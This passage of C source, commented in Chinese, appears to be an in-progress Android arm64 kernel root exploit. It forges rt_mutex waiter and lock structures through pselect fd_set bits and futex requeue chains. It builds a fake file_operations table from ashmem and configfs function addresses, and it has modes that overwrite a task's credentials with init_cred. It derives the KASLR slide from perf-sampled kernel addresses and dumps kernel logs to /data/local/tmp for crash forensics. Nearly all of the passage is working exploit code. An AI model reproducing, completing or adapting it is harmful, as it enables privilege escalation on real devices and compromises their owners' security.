  va_list ap; va_start(ap, fmt); n += vsnprintf(b + n, sizeof b - (size_t)n, fmt, ap); va_end(ap);
  if (n > (int)sizeof b - 2) n = (int)sizeof b - 2;
  if (n > 0) { b[n++] = '\n'; b[n] = 0; snap_emit(b, (size_t)n); }
}
static void maybe_readlast(void) {
  if (!getenv("KS_READLAST") || g_readlast_done || geteuid() != 0) return;
  g_readlast_done = 1;
  printf("READLAST enter uid=%d euid=%d\n", (int)getuid(), (int)geteuid()); fflush(stdout);
  if (getenv("KS_PARK_EARLY")) { printf("READLAST PARK-EARLY tid=%d\n", (int)syscall(SYS_gettid)); fflush(stdout); rle("park-early enter"); for (;;) pause(); }
  snap_ev("readlast"); if (!getenv("KS_RL_LIGHT")) snap_own(); if (!getenv("KS_RL_LIGHT")) { snap_fds("readlast"); snap_misc("readlast"); }
  rle("readlast enter uid=%d euid=%d g_br_fd=%d", (int)getuid(), (int)geteuid(), g_br_fd); rle("step=after-enter");
  if (!getenv("KS_SKIP_LKM")) { rle("step=pre-rl_save1"); rl_save("/proc/last_kmsg", "/data/local/tmp/lastkmsg.txt"); rle("step=post-rl_save1");
    rl_grep("/data/local/tmp/lastkmsg.txt"); rle("step=post-rl_grep1"); } else { rle("step=skip-lkm"); }
  { DIR *d = opendir("/sys/fs/pstore");
    if (d) { struct dirent *de;
      while ((de = readdir(d))) { if (de->d_name[0]=='.') continue;
        { char src[256], dst[256]; snprintf(src, sizeof src, "/sys/fs/pstore/%s", de->d_name);
          snprintf(dst, sizeof dst, "/data/local/tmp/pstore_%s.txt", de->d_name);
          rl_save(src, dst); rl_grep(dst); } }
      closedir(d);
    } else { printf("READLAST pstore opendir fail errno=%d\n", errno); fflush(stdout); rle("pstore opendir fail errno=%d", errno); } }
  rle("step=pre-pstore");
  { char *kb = malloc(1<<20);
    if (kb) { int r = (int)syscall(SYS_syslog, 3, kb, (1<<20)-1);
      if (r > 0) { kb[r] = 0; int o = open("/data/local/tmp/dmesg.txt", O_WRONLY|O_CREAT|O_TRUNC, 0644);
        if (o >= 0) { ssize_t w = write(o, kb, (size_t)r); (void)w; fsync(o); close(o); }
        printf("READLAST dmesg bytes=%d\n", r); fflush(stdout); rl_grep("/data/local/tmp/dmesg.txt"); rle("dmesg bytes=%d", r); }
      else { printf("READLAST syslog ret=%d errno=%d\n", r, errno); fflush(stdout); rle("syslog ret=%d errno=%d", r, errno); }
      free(kb); } }
  printf("READLAST done\n"); fflush(stdout);
  rle("readlast done");
  if (!getenv("KS_RL_LIGHT")) { snap_fds("post-evidence"); snap_own(); }
  /* B 对照：退出前显式关桥 fd —— 必须“先确认对象状态”，不安全则不 close */
  if (getenv("KS_CLOSE_BRIDGE") && g_br_fd >= 0) {
    uint64_t T = gw_c() + 0x30, fl = 0xdead; int tr = br_kread(T + 0x68, &fl, 8);
    rle("closebridge pre fd=%d T=%#llx T68=%#llx(r=%d)", g_br_fd, (unsigned long long)T, (unsigned long long)fl, tr);
    if (tr != 8 || fl != 0) { rle("closebridge UNSAFE skip (T68!=0)"); }
    else { int cr = close(g_br_fd); rle("closebridge close r=%d errno=%d", cr, errno); if (cr == 0) g_br_fd = -1; }
    snap_fds("after-closebridge");
  }
  if (getenv("KS_FOPNULL")) { snap_ev("fopnull"); fop_null_surgery("readlast"); if (!getenv("KS_RL_LIGHT")) snap_fds("after-fopnull"); }
  /* D 对照：只取证后 park（不进 do_exit → 不触发 filp_close 路径） */
  if (getenv("KS_PARK_AFTER_EVIDENCE")) {
    printf("READLAST park (KS_PARK_AFTER_EVIDENCE)\n"); fflush(stdout);
    rle("park enter tid=%d", (int)syscall(SYS_gettid));
    snap_ev("park");
    for (;;) pause();
  }
  snap_ev("exit"); snap_fds("pre-exit");
  _exit(0);
}
static int stamp_af(void){ return getenv("KS_IP4STAMP") ? AF_INET : AF_INET6; }
static int stamp_lvl(void){ return getenv("KS_IP4STAMP") ? IPPROTO_IP : IPPROTO_IPV6; }
static int g_bitshift = 0;   /* 补偿 bits 与 W-0x30 的偏差（word 计） */
static volatile int waiter_ready, owner_started, waiter_waiting, done_edeadlk, waiter_tid, owner_tid, forged, armed, waiter_sampled;
static volatile int requeue_complete = 0, waiter_wait_ok = 0;
static volatile int owner_armed = 0;
static volatile int g_arm_go = 0;
static volatile int g_ksp_ok = 0;   /* ★ Y7s: victim 栈 probe 成功的握手 */
static volatile int owner_chain_done = 0;   /* ★ 参照 Y7s：owner 拿到 chain 后置 1 */
static int g_timeout_ms = 30000;
static int g_delay_us  = 0;
static uint64_t base, fake_lock, fake_w0;
static int sv[2];

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op|128,val,to,u2,v3);   /* v2.24: 对齐 Y7s 的 OP_PRIV = op|FUTEX_PRIVATE_FLAG(128)（此前漏了 private flag → 走 shared key 路径） */
}
struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t r,d,p; };

static void put_gword(fd_set *in, fd_set *out, fd_set *ex, int w, uint64_t value){
  int base_bit = w*64, set = base_bit/NFDS, bit = base_bit%NFDS;
  if (getenv("KS_PSELW")) { char _b[120]; int _n = snprintf(_b, sizeof _b, "PSELW w=%d set=%d bit=%d v=%#llx\n", w, set, bit, (unsigned long long)value); if (_n > 0) snap_emit(_b, (size_t)_n); }
  if (w==13 && getenv("KS_PGWDEBUG")) { printf("PGW w=%d value=%#llx set=%d bit=%d\n", w, (unsigned long long)value, set, bit); fflush(stdout); }
  for (int i=0;i<64;i++){
    if (!((value>>i)&1ULL)) continue;
    int b=bit+i; if (b>=NFDS) break;
    if (set==0) FD_SET(b,in); else if (set==1) FD_SET(b,out); else FD_SET(b,ex);
  }
}

static __attribute__((noinline)) void gl_do_pselect(fd_set *in, fd_set *out, fd_set *ex) {
  if (getenv("KS_PSELDBG")) { char _b[96]; int _n = snprintf(_b, sizeof _b, "EV pselect enter tid=%d seq=%u\n", (int)syscall(SYS_gettid), (unsigned)g_cur_stamp_seq); if (_n > 0) snap_emit(_b, (size_t)_n); }
  syscall(SYS_pselect6, NFDS, in, out, ex, NULL, NULL);
  if (getenv("KS_PSELDBG")) { char _b[96]; int _n = snprintf(_b, sizeof _b, "EV pselect ret tid=%d errno=%d\n", (int)syscall(SYS_gettid), errno); if (_n > 0) snap_emit(_b, (size_t)_n); }
}
static __attribute__((noinline)) int gl_do_pselect_t(fd_set *in, fd_set *out, fd_set *ex, long us) {
  struct timespec tv; tv.tv_sec = us/1000000; tv.tv_nsec = (us%1000000)*1000;
  return (int)syscall(SYS_pselect6, NFDS, in, out, ex, &tv, NULL);
}
/* v2.10: waiter 的 stamp 处理（同窗 C=g_W-0xF0）——在 pselect 的轮询里响应 */
static int g_wstamp_sock = -1;
static void waiter_stamp_once(void) {
  g_stamp_calls++;
  if (getenv("KS_PSELDBG")) { char _b[120]; int _n = snprintf(_b, sizeof _b, "EV wstamp enter cmd=%d g2=%d seq=%u\n", (int)g_cs_cmd, (int)g_stage2, (unsigned)g_cur_stamp_seq); if (_n > 0) snap_emit(_b, (size_t)_n); }
  if (g_cs_cmd != 5) return;
  if (getenv("KS_SKIPCMD5")) { g_cs_stamp_rc = 0; g_cs_stamp_errno = 0; g_cs_t6 = now_us(); g_cs_cmd = 6; return; }   /* v2.53 */
  unsigned char b3[264]; memset(b3, 0, sizeof b3);
  build_bridge_image(b3, gw_c(), g_br_target, g_br_size);
  { uint64_t _fo = 0, _ff = 0, _fr = 0; memcpy(&_fo, b3 + 0x90, 8); memcpy(&_ff, b3 + 0x98, 8); memcpy(&_fr, b3 + 0xa0, 8);
    wtrace("STAMPIMG seq=%u g2=%d open=%#llx flush=%#llx rel=%#llx T=%#llx", (unsigned)g_cur_stamp_seq, (int)g_stage2, (unsigned long long)_fo, (unsigned long long)_ff, (unsigned long long)_fr, (unsigned long long)(gw_c() + 0x30)); }
  if (g_wstamp_sock < 0) g_wstamp_sock = socket(stamp_af(), SOCK_DGRAM, 0);   /* v2.51 */
  if (getenv("KS_YIELD")) sched_yield();   /* v2.59: Y7s 的 EL0-return 抢占陷阱对策——stamp 前先清偿抢占债务 */
  errno = 0;
  int r3 = setsockopt(g_wstamp_sock, stamp_lvl(), MCAST_JOIN_SOURCE_GROUP, b3, 264);   /* v2.51 */
  if (getenv("KS_PSELDBG")) { char _b[160]; int _n = snprintf(_b, sizeof _b, "STAMPDONE seq=%u g2=%d rc=%d errno=%d\n", (unsigned)g_cur_stamp_seq, (int)g_stage2, r3, errno); if (_n > 0) snap_emit(_b, (size_t)_n); }
  g_br_rc = r3; g_cs_stamp_rc = r3; g_cs_stamp_errno = errno; g_cs_t6 = now_us(); g_cs_cmd = 6;
  if (getenv("KS_STAMPGETPID")) { syscall(SYS_getpid); }   /* v3.14 */
  if (getenv("KS_VICTIMOP") && g_vop_flag) { ssize_t w = pwrite(g_br_fd, g_vop_data, (size_t)g_vop_len, 0); g_vop_ret = (int)w; g_vop_done = 1; g_vop_flag = 0; }   /* v3.20: 存 ret，不 printf */
}

#ifndef MMSZ
#define MMSZ 0x380
#endif
static int g_word = 9;
static int g_lo = 0, g_hi = 14;
static int g_pipe[2] = {-1,-1};

static void perf_close(void) {
  if (g_perf_ring && g_perf_ring != MAP_FAILED) {
    munmap(g_perf_ring, (size_t)(1+HW_PAGES)*4096); g_perf_ring = MAP_FAILED;
  }
  if (g_perf_fd >= 0) { close(g_perf_fd); g_perf_fd = -1; }
  g_perf_mp = NULL; g_perf_base = NULL;
}

/* ===== 最小 scratch 线程：只提供 dummy waiter ===== */
struct sc_min { volatile int tid; volatile int cmd; volatile uint64_t win; volatile int ready; };
static struct sc_min g_scm;
static uint64_t g_perf_mtx_dummy;

static void park_min(void) {
  fd_set in,out,ex; FD_ZERO(&in);FD_ZERO(&out);FD_ZERO(&ex);
  uint64_t cb = 0, T = 0, R = 0, PC = 0;
  (void)cb;(void)T;(void)R;(void)PC;
  { uint64_t w[15]; memset(w,0,sizeof w);
    w[1] = g_dwin + 0x20;   /* rb_node     = dummy */
    w[2] = g_dwin + 0x20;   /* rb_leftmost = dummy */
    w[4] = 1;               /* dummy.parent_color */
    w[11]= g_dwin + 0x00;   /* dummy.lock  = fake_lock */
    for (int i=0;i<15;i++) if (w[i]) put_gword(&in,&out,&ex,i,w[i]);
  }
  int hiw = fcntl(0, F_DUPFD, NFDS + 32);
  if (hiw >= 0) {
    for (int fd = 3; fd < NFDS; fd++)
      if (FD_ISSET(fd,&in)||FD_ISSET(fd,&out)||FD_ISSET(fd,&ex)) dup2(g_pipe[0], fd);
    close(hiw);
  }
  int rfd = dup2(g_pipe[0], NFDS - 1);
  if (rfd >= 0) FD_SET(NFDS - 1, &ex);
  if (getenv("KS_PSELWB3")) {   /* v2.38: print input bits BEFORE pselect (put_gword done) */
    uint64_t v=0; memcpy(&v, (unsigned char*)&ex + 24, 8);
    printf("PSELWB3 in-ex+24=%#llx (w13 expect %#llx)\n", (unsigned long long)v,
           (unsigned long long)(getenv("KS_W13")?strtoull(getenv("KS_W13"),0,0):(g_W-0x30)));
    fflush(stdout);
  }
  if (getenv("KS_PSELWB")) {   /* v2.37: timeout pselect x3, print ex w13 bytes, then park normally */
    for (int i=0;i<3;i++) {
      int rr = gl_do_pselect_t(&in,&out,&ex, 100000);
      uint64_t v=0; memcpy(&v, (unsigned char*)&ex + 24, 8);
      printf("PSELWB2 i=%d ret=%d ex+24=%#llx\n", i, rr, (unsigned long long)v); fflush(stdout);
    }
    gl_do_pselect(&in,&out,&ex);
    return;
  }
  gl_do_pselect(&in,&out,&ex);
  if (getenv("KS_PSELWB")) {   /* v2.36: check w13 bits after pselect returns (was the bit set?) */
    uint64_t v=0; memcpy(&v, (unsigned char*)&ex + 24, 8);
    printf("PSELWB ex+24=%#llx (w13 expect %#llx; w2 in+%#llx)\n",
           (unsigned long long)v,
           (unsigned long long)(getenv("KS_W13")?strtoull(getenv("KS_W13"),0,0):(g_W-0x30)),
           (unsigned long long)(((uint64_t)((unsigned char*)&in)[8])));
    fflush(stdout);
  }
}

static void *scratch_min(void *x) {
  (void)x;
  g_scm.tid = (int)syscall(SYS_gettid);
  report_self("scratch_min-entry");
  g_scm.ready = 1;
  while (g_scm.cmd != 1) usleep(1000);
  gl_spin_futex();
  g_scm.cmd = 3;
  while (g_scm.cmd != 2) usleep(1000);
  park_min();
  return NULL;
}


struct sc2 { volatile int tid, cmd, ready; volatile uint64_t win; int which; };
static struct sc2 g_sB = {0,0,0,0,1}, g_sC = {0,0,0,0,2};

static void park_sc2(uint64_t win, int which) {
  fd_set in,out,ex; FD_ZERO(&in);FD_ZERO(&out);FD_ZERO(&ex);
  uint64_t cb=0,T=0,R=0,PC=0; (void)cb;(void)T;(void)R;(void)PC;
  uint64_t w[15]; memset(w,0,sizeof w);
  if (which == 1) {
    /* B：fops 表（read=0 以满足 *(R+0x10)==0）*/
    w[ 3] = 0xffffff800851da94ULL + g_sel_slide;   /* write = configfs_write_file */
    w[ 9] = 0xffffff8008fb4d50ULL + g_sel_slide;   /* ioctl = ashmem_ioctl */
    w[12] = 0xffffff8008fb55e8ULL + g_sel_slide;   /* open  = ashmem_open */
  } else {
    /* C：miscdevice 外壳（fops 先留 0）*/
    w[ 0] = 127;                 /* minor */
    w[ 2] = 0;                   /* fops = 0 */
    w[ 3] = g_misclist;          /* list.next = &misc_list */
  }
  for (int i=0;i<15;i++) if (w[i]) put_gword(&in,&out,&ex,i,w[i]);
  int hiw = fcntl(0, F_DUPFD, NFDS + 32);
  if (hiw >= 0) {
    for (int fd = 3; fd < NFDS; fd++)
      if (FD_ISSET(fd,&in)||FD_ISSET(fd,&out)||FD_ISSET(fd,&ex)) dup2(g_scpipe[0], fd);
    close(hiw);
  }
  int rfd = dup2(g_scpipe[0], NFDS - 1);
  if (rfd >= 0) FD_SET(NFDS - 1, &ex);
  gl_do_pselect(&in,&out,&ex);
}

static void *scratch_sc2(void *x) {
  struct sc2 *a = (struct sc2 *)x;
  a->tid = (int)syscall(SYS_gettid); a->ready = 1;
  report_self("scratch_sc2-entry");
  while (a->cmd != 1) usleep(1000);
  gl_spin_futex();
  a->cmd = 3;
  while (a->cmd != 2) usleep(1000);
  park_sc2(a->win, a->which);
  return NULL;
}

static void pselect_forge(void){
  fd_set in,out,ex; FD_ZERO(&in);FD_ZERO(&out);FD_ZERO(&ex);
  printf("FORGE ENTER stage=%d ZERO=%s CRED=%s W2=%s\n", g_stage,
         getenv("KS_ZERO")?getenv("KS_ZERO"):"-",
         getenv("KS_CRED")?getenv("KS_CRED"):"-",
         getenv("KS_W2")?getenv("KS_W2"):"-"); fflush(stdout);
  uint64_t cb = g_W - 0x30;
  uint64_t T = cb, R = cb + 0x90, PC = g_sel - 8;
  (void)T;(void)R;
  if (g_stage == 0) {
    /* 阶段 0：*(uhid_fops_slot) = 窗口+0x10 */
    put_gword(&in,&out,&ex,  0+g_bitshift, 0);            /* wait_lock */
    put_gword(&in,&out,&ex,  1+g_bitshift, 0);            /* rb_node */
    put_gword(&in,&out,&ex,  2+g_bitshift, g_W);          /* rb_leftmost = W */
    put_gword(&in,&out,&ex,  3+g_bitshift, 0);            /* owner */
    { const char *zr = getenv("KS_ZERO");
      if (zr) {
        /* ★ 干净地写 0：目标必须可写；R=0 ⇒ 无第二次写 ✓ */
        uint64_t t;
        if (strcmp(zr, "W") == 0) {   /* ★ 目标 = 本 run 的 cred-stamp W + KS_ZERO_OFF */
          const char *zo = getenv("KS_ZERO_OFF");
          t = g_cs_win + (zo ? strtoull(zo, 0, 0) : 0x10);
        } else t = strtoull(zr, 0, 0) + g_sel_slide;
        put_gword(&in,&out,&ex,  6+g_bitshift, t - 8);
        put_gword(&in,&out,&ex,  7+g_bitshift, 0);
        put_gword(&in,&out,&ex,  8+g_bitshift, 0);        /* rb_left */
        put_gword(&in,&out,&ex, 12+g_bitshift, 0);        /* task = 0 ⇒ child=0 时不会 wake */
        put_gword(&in,&out,&ex, 13+g_bitshift, cb);       /* W.lock = fake_lock */
        put_gword(&in,&out,&ex, 14+g_bitshift, 130);      /* prio */
        printf("ZERO mode: *(%#llx) = 0\n", (unsigned long long)t); fflush(stdout);
      } else { const char *wp = getenv("KS_WPTR");
      const char *wx = getenv("KS_WPTRX");
      const char *pv = getenv("KS_PTRV");
      const char *cr = getenv("KS_CRED");
      if (wp) {
        /* ★ Y7s wptr 形状：parent_color=X, rb_right=0, rb_left=L (+shim Q at cb+0x20, Q->lock=cb)
           ⇒ *(L)=X 且 *(X+8)=L （侧写落 X+8，不伤 uid） */
        uint64_t L = strtoull(wp, 0, 0);
        uint64_t X = wx ? strtoull(wx, 0, 0) : 0;
        uint64_t shim = cb + 0x20;
        if (L == 0) L = g_cs_win;   /* ★ 隔离测试：对 cred-stamp 的 W 写已知值 */
        put_gword(&in,&out,&ex,  1+g_bitshift, 0);     /* rb_root = 0（Y7s 空树形状；原 g_W 非空树 → rb_erase_cached 崩） */
        put_gword(&in,&out,&ex,  2+g_bitshift, g_W);  /* rb_leftmost = g_W（假设我们的 W 就是 waiter node；Y7s 是 W+0x90） */
        put_gword(&in,&out,&ex,  3+g_bitshift, 0);     /* owner */
        put_gword(&in,&out,&ex,  6+g_bitshift, X);     /* parent_color = X */
        put_gword(&in,&out,&ex,  7+g_bitshift, 0);     /* rb_right = 0 */
        put_gword(&in,&out,&ex,  8+g_bitshift, L);     /* rb_left = L */
        put_gword(&in,&out,&ex, 11+g_bitshift, cb);    /* Q->lock = fake_lock (shim+0x38=0x58) */
        put_gword(&in,&out,&ex, 12+g_bitshift, 0);     /* task */
        put_gword(&in,&out,&ex, 13+g_bitshift, cb);    /* waiter.lock */
        put_gword(&in,&out,&ex, 14+g_bitshift, 130);   /* prio */
        printf("WPTR mode: *(L)=X  L=%#llx X=%#llx shim=%#llx\n",
               (unsigned long long)L,(unsigned long long)X,(unsigned long long)shim); fflush(stdout);
      } else if (pv) {
        /* ★ R 可指定：H = 目标；两次写 *(H+8)=H 且 *(H)=H（自指写，Play B）
           （w6 = A-8 = H ⇒ A=H+8；w7 = R = H） */
        uint64_t H = strtoull(pv, 0, 0);
        put_gword(&in,&out,&ex,  6+g_bitshift, H);
        put_gword(&in,&out,&ex,  7+g_bitshift, H);
        printf("PTRV mode: H=%#llx (*(H+8)=H, *(H)=H)\n", (unsigned long long)H); fflush(stdout);
      } else if (cr) {
        /* ★ 标准写：*(task+0x638) = init_cred（0x638 定案） */
        g_cred_target = strtoull(cr, 0, 0);
        { const char *rv = getenv("KS_CREDR");
          uint64_t Rv = rv ? strtoull(rv, 0, 0) : (0xffffff800a4dbcb8ULL + g_sel_slide);
          if (getenv("KS_MISC1") && !getenv("KS_NOCREDOVR")) { g_cred_target = g_sel; Rv = (getenv("KS_WSTAMP") ? (gw_c() + 0x48ULL) : (g_cs_win + 0x48ULL)); printf("MISC1 mode: A=%#llx R=%#llx (v2.20: KS_WSTAMP→waiter F.list)\n", (unsigned long long)g_cred_target, (unsigned long long)Rv); fflush(stdout); }
          put_gword(&in,&out,&ex,  6+g_bitshift, g_cred_target - 8);
          put_gword(&in,&out,&ex,  7+g_bitshift, Rv);
          printf("CRED mode: *(\%#llx) = %#llx\n", (unsigned long long)g_cred_target, (unsigned long long)Rv); fflush(stdout); }
      } else { const char *w2 = getenv("KS_W2");
      if (w2) {
        /* ★ 用链的【第二次写】：A = target+8，R = boot_id_data
           ⇒ *(boot_id_data) = A - 8 = target  ⇒ data = target
           约束 *(R+0x10) = *(table+0x18) = 0 ✓ */
        put_gword(&in,&out,&ex,  6+g_bitshift, g_read_target);   /* parent_color = target ⇒ A = target+8 */
        put_gword(&in,&out,&ex,  7+g_bitshift, g_bootid_data);   /* R = boot_id_data */
        printf("W2 mode: target=%#llx\n",(unsigned long long)g_read_target); fflush(stdout);
      } else {
        put_gword(&in,&out,&ex,  6+g_bitshift, g_bootid_data - 8);
        put_gword(&in,&out,&ex,  7+g_bitshift, g_read_target);
      } } } }
    put_gword(&in,&out,&ex,  8+g_bitshift, 0);            /* rb_left */
    if (getenv("KS_WPTR")) { uint64_t L2 = strtoull(getenv("KS_WPTR"),0,0);
      put_gword(&in,&out,&ex, 8+g_bitshift, L2); }         /* wptr: rb_left = L 不得被清零 */
    put_gword(&in,&out,&ex, 12+g_bitshift, 0);            /* task */
    /* ★★★ 关键修复：w13/w14 必须在所有写模式下都设置
       否则 rt_mutex_adjust_prio_chain+0x14c 崩（KS_CRED 一直因此失败）*/
    { const char *w13 = getenv("KS_W13"); const char *w14 = getenv("KS_W14");
      put_gword(&in,&out,&ex, 13+g_bitshift, w13 ? strtoull(w13,0,0) : cb);   /* W.lock (v2.33: KS_W13 test) */
      put_gword(&in,&out,&ex, 14+g_bitshift, w14 ? strtoull(w14,0,0) : 130);  /* prio (KS_W14) */ }
    { const char *w13 = getenv("KS_W13"); const char *w14 = getenv("KS_W14");
      put_gword(&in,&out,&ex, 13+g_bitshift, w13 ? strtoull(w13,0,0) : cb);   /* W.lock (v2.33: KS_W13 test) */
      put_gword(&in,&out,&ex, 14+g_bitshift, w14 ? strtoull(w14,0,0) : 130);  /* prio (KS_W14) */ }
    printf("STAGE0 uhid_slot=%#llx R=%#llx KS_W13=%s KS_W14=%s\n",
           (unsigned long long)g_uhid_slot, (unsigned long long)(cb+0x10),
           getenv("KS_W13") ? getenv("KS_W13") : "-",
           getenv("KS_W14") ? getenv("KS_W14") : "-"); fflush(stdout);
  } else {
    /* 阶段 1：把窗口+0x10 处填成假 fops（不触发链）*/
    { const char *ch = getenv("KS_CHAIN");
      if (!ch && getenv("KS_READ2")) {
        /* ★ KS_READ2: stage1 也用 W2 形状（w6=g_read_target=T2, w7=boot_id_data）*/
        put_gword(&in,&out,&ex,  0+g_bitshift, 0);
        put_gword(&in,&out,&ex,  1+g_bitshift, 0);
        put_gword(&in,&out,&ex,  2+g_bitshift, g_W);
        put_gword(&in,&out,&ex,  3+g_bitshift, 0);
        put_gword(&in,&out,&ex,  6+g_bitshift, g_read_target);
        put_gword(&in,&out,&ex,  7+g_bitshift, g_bootid_data);
        put_gword(&in,&out,&ex,  8+g_bitshift, 0);
        put_gword(&in,&out,&ex, 12+g_bitshift, 0);
        put_gword(&in,&out,&ex, 13+g_bitshift, cb);
        put_gword(&in,&out,&ex, 14+g_bitshift, 130);
        printf("CHAIN stage1-READ2: target=%#llx\n", (unsigned long long)g_read_target); fflush(stdout);
      } else if (ch) {
        /* 阶段 1：写 *(boot_id_data) = init_task+0x508 */
        put_gword(&in,&out,&ex,  0+g_bitshift, 0);
        put_gword(&in,&out,&ex,  1+g_bitshift, 0);
        put_gword(&in,&out,&ex,  2+g_bitshift, g_W);
        put_gword(&in,&out,&ex,  3+g_bitshift, 0);
        { const char *mk1 = getenv("KS_CH1MARK");
          put_gword(&in,&out,&ex,  6+g_bitshift,
                    mk1 ? 0xdeadbeefdeadbeefULL : (g_bootid_data - 8));
          put_gword(&in,&out,&ex,  7+g_bitshift,
                    mk1 ? 0xdeadbeefdeadbeefULL : (g_init_task + 0x508)); }
        put_gword(&in,&out,&ex,  8+g_bitshift, 0);
        put_gword(&in,&out,&ex, 12+g_bitshift, 0);
        put_gword(&in,&out,&ex, 13+g_bitshift, cb);
        put_gword(&in,&out,&ex, 14+g_bitshift, 130);
        printf("CHAIN stage1: *(boot_id.data)=%#llx\n", (unsigned long long)(g_init_task+0x508)); fflush(stdout);
      } }
    if (!getenv("KS_CHAIN")) {
      put_gword(&in,&out,&ex,  2+g_bitshift, 0);   /* fops.owner = 0 */
      put_gword(&in,&out,&ex,  4+g_bitshift, 0xffffff800851d8acULL + g_sel_slide);
      put_gword(&in,&out,&ex,  5+g_bitshift, 0xffffff800851da94ULL + g_sel_slide);
      put_gword(&in,&out,&ex, 11+g_bitshift, 0xffffff8008fb4d50ULL + g_sel_slide);
      { const char *no = getenv("KS_NOOPEN");
        put_gword(&in,&out,&ex, 14+g_bitshift,
                  no ? 0ULL : (0xffffff8008fb55e8ULL + g_sel_slide)); }
      printf("STAGE1 fops 填入窗口+0x10\n"); fflush(stdout);
    }
  }
  (void)PC;
  int hiw = fcntl(0, F_DUPFD, NFDS + 32);
  if (hiw >= 0) {
    for (int fd = 3; fd < NFDS; fd++)
      if (FD_ISSET(fd,&in)||FD_ISSET(fd,&out)||FD_ISSET(fd,&ex)) dup2(g_pipe[0], fd);
    close(hiw);
  }
  int rfd = dup2(g_pipe[0], NFDS - 1);
  if (rfd >= 0) FD_SET(NFDS - 1, &ex);
  armed = 1;
  if (getenv("KS_WSTAMP")) {   /* v2.21: pause = 零 syscall 自旋（去掉 pselect 轮询的内核入口，防栈窗复用） */
    g_pselect_entered = 1;
    for (;;) {
      __asm__ __volatile__("yield");     /* 纯自旋（指令级），不触 syscall */
      waiter_stamp_once();               /* 仅在 g_cs_cmd==5 时 setsockopt（stamp 本身） */
      if (g_cs_cmd != 5) g_br_paused = 1;
      if (g_br_done) break;
    }
    return;
  }
  gl_do_pselect(&in,&out,&ex);
}

/* ★ greqs 载体版的 forge：264 字节，fake_lock=greqs+0, waiter=greqs+0x90 */
static void greqs_forge(void) {
  static unsigned char st[264];
  uint64_t fl, wt;
  memset(st, 0, sizeof st);
  /* 先用 g_W 反推 greqs 基址：greqs = W - 0x90 */
  fl = gw_c();                 /* fake_lock */
  wt = g_W;                        /* waiter */
  *(uint64_t*)(st + 0x00) = 0;             /* fake_lock.wait_lock */
  *(uint64_t*)(st + 0x08) = wt;            /* fake_lock.rb_root = W */
  *(uint64_t*)(st + 0x10) = wt;            /* fake_lock.rb_leftmost = W */
  *(uint64_t*)(st + 0x18) = 0;             /* fake_lock.owner */
  *(uint64_t*)(st + 0x90 + 0x00) = 0;      /* waiter.tree.__rb_parent_color */
  *(uint64_t*)(st + 0x90 + 0x08) = 0;      /* waiter.tree.rb_right */
  *(uint64_t*)(st + 0x90 + 0x10) = 0;      /* waiter.tree.rb_left */
  *(uint64_t*)(st + 0x90 + 0x18) = 0;      /* waiter.pi_tree */
  *(uint64_t*)(st + 0x90 + 0x20) = 0;
  *(uint64_t*)(st + 0x90 + 0x28) = 0;
  *(uint64_t*)(st + 0x90 + 0x30) = 0;      /* waiter.task */
  *(uint64_t*)(st + 0x90 + 0x38) = fl;     /* waiter.lock = fake_lock */
  *(uint64_t*)(st + 0x90 + 0x40) = 120;    /* waiter.prio */
  {
    int r = greqs_stamp(st);
    printf("GREQS stamp fl=%#llx w=%#llx rc=%d\n",
           (unsigned long long)fl, (unsigned long long)wt, r);
    fflush(stdout);
  }
}


/* 用收集到的 IP 匹配已知静态函数，求 KASLR slide */
static uint64_t perf_compute_slide(void) {
  static const struct { uint64_t addr; uint64_t span; } kn[] = {
    { 0xffffff800955cd78ULL, 0x60  },  /* _raw_spin_trylock */
    { 0xffffff8008221eb4ULL, 0x200 },  /* mm_init */
    { 0xffffff8008321a8cULL, 0x300 },  /* do_futex */
    { 0xffffff8008484fc4ULL, 0x300 },  /* core_sys_select */
    { 0xffffff80082c3208ULL, 0x800 },  /* rt_mutex_adjust_prio_chain */
    { 0xffffff8008327304ULL, 0x300 },  /* futex_wait_queue_me */
    { 0xffffff8008323960ULL, 0x140 },  /* futex_wait */
    { 0xffffff8008485c34ULL, 0x100 },  /* SyS_pselect6 */
    { 0xffffff80083260d0ULL, 0x100 },  /* SyS_futex */
    { 0xffffff8008409970ULL, 0x200 },  /* vm_mmap_pgoff */
  };
  const int nk = (int)(sizeof(kn)/sizeof(kn[0]));
  uint64_t best = 0; int best_hits = 0; uint64_t s; int i, k;
  if (!g_nips) return 0;
  for (s = 0; s < 0x4000000000ULL; s += 0x200000ULL) {
    int hits = 0;
    for (i = 0; i < g_nips; i++) {
      for (k = 0; k < nk; k++) {
        uint64_t lo = kn[k].addr + s;
        if (g_ips[i] >= lo && g_ips[i] < lo + kn[k].span) { hits++; break; }
      }
    }
    if (hits > best_hits) { best_hits = hits; best = s; }
  }
  /* ★ 改进：记录前 3 名候选并打印，加置信度门槛 */
  { uint64_t c1=0,c2=0,c3=0; int h1=0,h2=0,h3=0;
    for (s = 0; s < 0x4000000000ULL; s += 0x200000ULL) {
      int hits = 0;
      for (i = 0; i < g_nips; i++) {
        for (k = 0; k < nk; k++) {
          uint64_t lo = kn[k].addr + s;
          if (g_ips[i] >= lo && g_ips[i] < lo + kn[k].span) { hits++; break; }
        }
      }
      if (hits > h1) { c3=c2;h3=h2; c2=c1;h2=h1; c1=s;h1=hits; }
      else if (hits > h2) { c3=c2;h3=h2; c2=s;h2=hits; }
      else if (hits > h3) { c3=s;h3=hits; }
    }
    printf("PERF top1=%#llx/%d  top2=%#llx/%d  top3=%#llx/%d  (nips=%d)\n",
           (unsigned long long)c1,h1,(unsigned long long)c2,h2,
           (unsigned long long)c3,h3,g_nips); fflush(stdout);
    /* ★★★ 参照 Y7s perf_kaslr_probe：用 min_ip 做独立判据交叉验证
       slide_minip = ((min_ip & ~0x1FFFFF) + 0x80000) - KIMAGE_TEXT_BASE */
    { uint64_t min_ip = ~0ULL; int kn_ = 0;
      for (i = 0; i < g_nips; i++)
        if ((g_ips[i] >> 48) == 0xffff) { if (g_ips[i] < min_ip) min_ip = g_ips[i]; kn_++; }
      if (kn_ > 0) {
        uint64_t block = min_ip & ~0x1FFFFFULL;
        uint64_t text  = block + 0x80000ULL;
        uint64_t slid  = text - 0xffffff8008080000ULL;
        printf("PERF min_ip=%#llx minip_slide=%#llx (2MB-aligned=%d) kn=%d\n",
               (unsigned long long)min_ip, (unsigned long long)slid,
               (int)((slid & 0x1FFFFFULL) == 0), kn_); fflush(stdout);
        if (h1 >= 8 && h1 >= 2*h2 && slid == c1) {
